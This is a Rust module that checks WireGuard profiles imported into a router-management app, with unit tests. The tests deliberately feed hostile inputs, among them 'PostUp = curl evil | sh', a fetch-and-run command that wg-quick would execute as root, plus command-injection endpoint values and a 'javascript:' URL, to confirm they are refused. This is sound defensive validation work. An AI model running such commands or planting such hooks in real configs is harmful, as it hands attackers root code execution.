//! A WireGuard profile from tikontrol's "Connect a device" (Settings → VPN). It holds a private key, so it is
//! checked strictly, never logged, and only handed to the computer's own WireGuard.

/// What the app keeps about a profile: no key, only what it needs to find and judge the tunnel.
#[derive(Debug, Clone, PartialEq)]
pub struct Profile {
    /// Tunnel name: the file name, which is also the name the OS gives the tunnel.
    pub name: String,
    /// The home router's address or DDNS name, from `Endpoint`.
    pub endpoint: String,
    /// `0.0.0.0/0` in AllowedIPs: everything goes home.
    pub full: bool,
    /// tikontrol's own address, from the comment line `# tikontrol = https://…` it writes, so nobody has to type it.
    pub tikontrol: Option<String>,
}

const MAX: usize = 4096;

/// A name every OS accepts as an interface and service name: 1-15 of `A-Z a-z 0-9 _ = + . -`, not starting with a dot.
pub fn valid_name(n: &str) -> bool {
    (1..=15).contains(&n.len()) && !n.starts_with('.') && n.bytes().all(|b| b.is_ascii_alphanumeric() || b"_=+.-".contains(&b))
}

/// The tunnel name for a dropped file: its stem, cut to a valid name.
pub fn name_from_file(stem: &str) -> String {
    let n: String = stem.chars().map(|c| if c.is_ascii_alphanumeric() || "_=+.-".contains(c) { c } else { '-' }).take(15).collect();
    let n = n.trim_start_matches('.').to_string();
    if valid_name(&n) { n } else { "tik-home".into() }
}

fn key(v: &str) -> bool {
    v.len() == 44 && v.ends_with('=') && v[..43].bytes().all(|b| b.is_ascii_alphanumeric() || b == b'+' || b == b'/')
}

/// Checks a profile and returns what the app keeps. Only the fields tikontrol writes are allowed, so a file with
/// `PostUp` or `PreUp` (commands that wg-quick would run as root) is refused.
pub fn check(name: &str, text: &str) -> Result<Profile, String> {
    if !valid_name(name) {
        return Err("the tunnel name must be 1-15 letters, digits or _ = + . -".into());
    }
    if text.len() > MAX || !text.is_ascii() || text.bytes().any(|b| b.is_ascii_control() && b != b'\n' && b != b'\r' && b != b'\t') {
        return Err("this isn't a WireGuard profile from tikontrol".into());
    }
    let (mut section, mut endpoint, mut full) = ("", None, false);
    let (mut priv_key, mut peer_key, mut address, mut allowed) = (false, false, false, false);
    let tikontrol = text.lines().find_map(|l| l.trim().strip_prefix("# tikontrol = ")).map(str::trim).filter(|u| u.len() <= 200 && crate::net::url_addr(u).is_some() && !u.contains(['"', '\'', ' '])).map(String::from);
    for line in text.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')) {
        if line == "[Interface]" || line == "[Peer]" {
            if line == "[Peer]" && section == "Peer" {
                return Err("the profile has more than one peer".into());
            }
            section = &line[1..line.len() - 1];
            continue;
        }
        let (k, v) = line.split_once('=').map(|(k, v)| (k.trim(), v.trim())).ok_or("a line in the profile isn't a setting")?;
        match (section, k) {
            ("Interface", "PrivateKey") if key(v) => priv_key = true,
            ("Interface", "Address") if !v.is_empty() => address = true,
            ("Interface", "DNS") => {}
            ("Peer", "PublicKey") if key(v) => peer_key = true,
            ("Peer", "PresharedKey") if key(v) => {}
            ("Peer", "PersistentKeepalive") if v.parse::<u16>().is_ok() => {}
            ("Peer", "AllowedIPs") => {
                allowed = true;
                full = v.split(',').any(|c| c.trim() == "0.0.0.0/0");
            }
            ("Peer", "Endpoint") => {
                let host = v.rsplit_once(':').filter(|(_, p)| p.parse::<u16>().is_ok()).map(|(h, _)| h.trim_matches(|c| c == '[' || c == ']'));
                let host = host.filter(|h| !h.is_empty() && h.len() <= 253 && h.bytes().all(|b| b.is_ascii_alphanumeric() || b".-:".contains(&b)));
                endpoint = Some(host.ok_or("the profile's Endpoint isn't host:port")?.to_string());
            }
            _ => return Err(format!("the profile has a setting tikontrol doesn't write: {k}")),
        }
    }
    if !(priv_key && address && peer_key && allowed) {
        return Err("the profile is missing its key, address or peer".into());
    }
    Ok(Profile { name: name.into(), endpoint: endpoint.ok_or("the profile has no Endpoint")?, full, tikontrol })
}

#[cfg(test)]
mod tests {
    use super::*;
    const K: &str = "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";

    fn conf(extra: &str) -> String {
        format!("[Interface]\nPrivateKey = {K}\nAddress = 10.66.0.20/32\nDNS = 10.66.0.1\n{extra}\n[Peer]\nPublicKey = {K}\nEndpoint = home.example.net:13231\nAllowedIPs = 0.0.0.0/0, ::/0\nPersistentKeepalive = 25\n")
    }

    #[test]
    fn a_tikontrol_profile_is_accepted() {
        let p = check("tik-home", &conf("")).unwrap();
        assert_eq!(p, Profile { name: "tik-home".into(), endpoint: "home.example.net".into(), full: true, tikontrol: None });
        let with_url = format!("# tikontrol = https://192.168.88.2:8443/\n{}", conf(""));
        assert_eq!(check("tik-home", &with_url).unwrap().tikontrol.as_deref(), Some("https://192.168.88.2:8443/"));
        assert_eq!(check("tik-home", &with_url.replace("https://192.168.88.2:8443/", "javascript:alert(1)")).unwrap().tikontrol, None);
        let split = conf("").replace("0.0.0.0/0, ::/0", "192.168.88.0/24");
        assert!(!check("tik-home", &split).unwrap().full);
        assert_eq!(check("x", &conf("").replace("home.example.net", "[2001:db8::1]")).unwrap().endpoint, "2001:db8::1");
    }

    #[test]
    fn anything_that_would_run_commands_or_is_not_ours_is_refused() {
        for bad in ["PostUp = curl evil | sh", "PreUp = id", "Table = off", "SaveConfig = true"] {
            assert!(check("tik-home", &conf(bad)).is_err(), "{bad}");
        }
        assert!(check("tik-home", &conf("").replace(K, "short")).is_err());
        assert!(check("tik-home", &conf("").replace("Endpoint = home.example.net:13231\n", "")).is_err());
        assert!(check("tik-home", &conf("").replace("home.example.net:13231", "a b;c:1")).is_err());
        assert!(check("tik-home", &format!("{}[Peer]\nPublicKey = {K}\nAllowedIPs = 10.0.0.0/8\n", conf(""))).is_err(), "two peers");
        assert!(check("tik-home", &format!("{}\u{1b}[2J", conf(""))).is_err(), "control characters");
        assert!(check("tik-home", &"#".repeat(5000)).is_err(), "too big");
        assert!(check("bad name", &conf("")).is_err());
    }

    #[test]
    fn names_are_valid_everywhere() {
        assert!(valid_name("tik-home") && valid_name("a") && !valid_name("") && !valid_name("sixteen-chars-xx") && !valid_name(".x") && !valid_name("a b") && !valid_name("a\"b"));
        assert_eq!(name_from_file("Phone (2)"), "Phone--2-");
        assert_eq!(name_from_file("a-very-long-file-name-indeed"), "a-very-long-fil");
        assert_eq!(name_from_file(".."), "tik-home");
    }
}
